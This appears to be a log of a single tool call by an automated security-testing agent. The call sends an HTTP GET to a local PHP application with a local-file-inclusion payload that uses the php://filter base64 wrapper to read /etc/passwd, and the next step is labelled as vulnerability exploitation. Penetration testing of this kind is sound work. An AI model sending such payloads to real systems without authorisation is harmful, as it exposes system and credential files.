# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含base64编码内容或环境变量泄露","directly_call_identifier":"sku_system_lfi_php_filter_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"file=php://filter/convert.base64-encode/resource=/etc/passwd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

